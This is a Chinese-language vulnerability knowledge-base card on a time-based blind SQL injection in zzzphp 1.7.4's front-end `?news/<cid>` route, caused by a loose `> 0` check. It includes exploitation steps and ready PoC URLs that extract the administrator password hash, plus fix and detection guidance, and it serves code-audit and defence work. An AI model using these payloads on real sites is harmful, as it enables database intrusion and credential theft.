---
id: web-generic-sqli-zzzphp-front-route-cid-weak-compare-time-blind
title: zzzphp 1.7.4 前台路由 ?news/<cid> 弱类型比较 >0 通过后直接拼接 SQL：用 7>sleep() 等构造无空格时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: front-route-path-weak-compare-concat-time-blind
tags:
- php
- sqli
- mysql
- zzzphp
- route-path
- weak-comparison
- time-based-blind
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: 1.7.4（原文审计版本；1.7.5 前台已对 REQUEST_URI 调用 danger_key）
verification:
  verified_by: V1235
  verified_at: '2026-12-14T08:40:55+08:00'
  notes: 已对照原文与26张图片核对；checklocation 弱比较 cid>0、ParseGlobal 直拼、7+sleep/7-sleep/7>sleep 延时与 exp 均与原文一致；affected 1.7.4 按原文
url: /docs/web/generic/sqli/web-generic-sqli-zzzphp-front-route-cid-weak-compare-time-blind/
draft: false
kb_aliases:
- zzzphp 前台 SQL 注入
- getlocation 注入
- news/7 注入
- 路由路径弱比较
- 7>sleep 盲注
---

## 一句话结论

zzzphp 1.7.4 前台把 URL 路径 `?news/7` 中的 `7` 经 `getlocation()`/`checklocation()` 解析为 `cid`，用弱类型比较 `if ($cid > 0)` 判定合法后直接拼接进 `ParseGlobal()` 的 SQL；`7abcd` 这类"数字开头"的值也能通过比较，且前台未调用 `danger_key()`，攻击者用 `?news/7>sleep(0.03)`、`7+sleep()`、`7-sleep()` 等无空格 payload 即可时间盲注并拖出管理员密码哈希。

## 原理

- **路径参数解析**：`zzz_client.php` 中 `$location=getlocation(); ParseGlobal(G('sid'),G('cid'));`。`getlocation()` 取 `$_SERVER['REQUEST_URI']`，`parse_url` 后把 query 按 `/` 拆成 `$q`（如 `news`）与 `$p`（如 `7`），命中模型列表后调用 `checklocation($q,$p)`。
- **弱比较决定走向**：`checklocation` 中 `if (ifnum($p))` 不成立时，`$p = sub_left($p,'='); $cid = sub_left($p,'&'); if ($cid > 0) $GLOBALS['cid'] = $cid; return 'content';`。PHP 弱类型下 `"7abcd" > 0` 为真，因此 `?news/7abcd` 也能把 `cid` 设为该字符串。
- **直接拼接**：`ParseGlobal()`（`inc/zzz_db.php`）在 `elseif ($cid > 0)` 分支执行 `db_load_sql_one('select * from [dbpre]sort where sid=(select c_sid from [dbpre]content where cid='.$cid.')')`，`cid` 未经转义/参数化；`[dbpre]` 由 `db_load_sql_one` 替换为真实表前缀。
- **无空格注入**：前台未经过 `danger_key`，但 URL 中仍不能有空格；`cid` 需数字开头。实测 `7+sleep(0.01)`、`7-sleep(0.03)`、`7>sleep(0.03)`、`7<sleep(0.03)` 都能产生延时（`+`/`-`/比较运算中 `sleep()` 被求值；原文未解释具体原因，实测 2.67~2.9s）。
- **取数**：用 `[dbpre]` 与 `+` 替代空格：`7>sleep(0.03*(ord(mid((select(password)from([dbpre]user)where+uid<2),1,1))<106))`，逐位提取管理员密码哈希。
- **工具细节**：Python `requests` 会自动 URL 编码把 `<>` 变成 `%3E%3C`，导致延时失败；应使用 `urllib.request` 或 Burp 直接发送原始字符。

## 触发条件

- zzzphp 1.7.4 前台（`index.php` 只 require `inc/zzz_client.php`），URL 路径形态 `?<模型>/<值>`。
- `checklocation` 用 `$cid > 0` 弱比较且随后直接拼接 SQL。
- 请求行可发送原始 `>`/`<`/`+`/`-`/`(`/`)`（不经自动 URL 编码）。

## 利用步骤

1. 访问 `/?news/7`，在 `getlocation()` 后临时 `echo G('cid');exit;` 确认 `cid` 来自路径（或直接观察 `?news/7abcd` 页面正常）。
2. 在 MySQL 控制台验证 `cid=7+sleep(0.01)`、`7>sleep(0.03)` 的延时与行数关系。
3. 构造盲注：`?news/7>sleep(0.03*(ord(mid(user(),1,1))<97))`，用 `<`/`>` 二分逐位判断。
4. 取表数据：`?news/7>sleep(0.03*(ord(mid((select(password)from([dbpre]user)where+uid<2),1,1))<106))`。
5. 用 `urllib.request` 脚本（`timeout=1`，请求超时即判定该位小于阈值）逐位跑出 16 位哈希。

## PoC

```http
GET /zzzphp/?news/7>sleep(0.03) HTTP/1.1
Host: 127.0.0.1
```

取管理员密码哈希：

```text
/zzzphp/?news/7>sleep(0.03*(ord(mid((select(password)from([dbpre]user)where+uid<2),1,1))<106))
```

原文实测：数据库内 `cid=7>sleep(0.03)` 返回 1 行约 2.68s；脚本逐位提取出 16 位管理员密码哈希。

## 变体与关联

- 同产品后台 REQUEST_URI 黑名单注入与 1.7.5 绕过见关联卡（`cid=(sleep(...))`、BENCHMARK/like/in）。
- 其他 CMS 路由/路径参数注入：[[web-generic-sqli-jizhicms-jizhi-route-fallback-url-path]]、[[web-generic-sqli-cms-request-uri-path-language-blind]]。
- 通用技巧：弱类型比较 `>0` 可被"数字开头字符串"满足；比较/算术运算中函数被求值可制造延时；`[dbpre]` 占位符与 `+`/括号避开空格。
- 边界：`ifnum()` 改为严格数字校验、`cid` 强制 `intval`、参数化查询或前台对 REQUEST_URI 先过 `danger_key`（1.7.5 的做法）时，本链失效或需改换 payload。

## 检测与防御

- **修复**：`cid` 等路径参数强制整数（`intval`）并参数化查询；不要用 `> 0` 弱比较判断数字。
- **加固**：前台路由参数白名单/正则；统一对 REQUEST_URI 过滤危险函数与符号；WAF 覆盖 `sleep(`/`benchmark(`/`[dbpre]`/比较符盲注形态。
- **检测**：访问日志中出现 `?news/7>`、`+sleep(`、`-sleep(`、`ord(mid(` 等路径；同一来源大量近似 URL 且响应时间呈阶梯；管理员密码哈希泄露后轮换。
